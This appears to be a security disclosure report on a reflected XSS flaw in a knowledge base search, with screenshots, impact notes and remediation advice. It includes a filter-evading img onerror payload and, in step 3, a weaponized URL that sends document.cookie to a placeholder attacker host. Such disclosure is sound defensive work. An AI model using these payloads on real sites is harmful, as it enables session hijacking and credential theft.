## Title
Unauthenticated Reflected XSS in Knowledge Base Search Allows Arbitrary JavaScript Execution

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
An unauthenticated Reflected Cross-Site Scripting (`XSS`) vulnerability exists in the knowledge base search at `https://kb.pwnedbox.site/`. User input is reflected into the HTTP response without context-aware output encoding. A mixed-case `<imG>` tag with an onerror handler and Unicode-escaped `alert()` executes arbitrary JavaScript in a victim's browser.

## Vulnerable Endpoint
`https://kb.pwnedbox.site/`

## Payload Used
```
  cybrnoob'"<><imG src=x onerror=\u0061lert(1)>
```
## POC / Steps to Reproduce
1. Interacting with the search box at `https://kb.pwnedbox.site/` reveals that the input is vulnerable to injection attacks.
    <img width="516" height="273" alt="Screenshot 2026-11-29 at 10 17 13 PM" src="https://github.com/user-attachments/assets/c3939b90-5e6f-4258-bde4-c2b52325ebb7" />

2. Inject the payload `cybrnoob'"<><imG src=x onerror=\u0061lert(1)>` and observe that the payload is executed and reflected in the source code.
    <img width="960" height="540" alt="SCR-20261129-tdvz" src="https://github.com/user-attachments/assets/f7121f8a-9171-4e60-b227-9459bae953e4" />
    <img width="960" height="540" alt="SCR-20261129-tdze" src="https://github.com/user-attachments/assets/e435fdae-3016-4517-a6f9-b514aa045882" />

3. Craft a weaponized URL (e.g., `https://kb.pwnedbox.site/?q=<imG src=x onerror=\u0066etch('https://attacker.tld/steal?c='+document.cookie)>`) and deliver it to a victim via phishing, malicious link, or social engineering; upon opening the link, the payload executes in the victim's browser origin without any user interaction beyond clicking the link.

## Impact / Risk
1. An attacker can steal session cookies and impersonate the victim.
2. Malicious script can display fake login forms and steal credentials.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat all parameters as untrusted.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
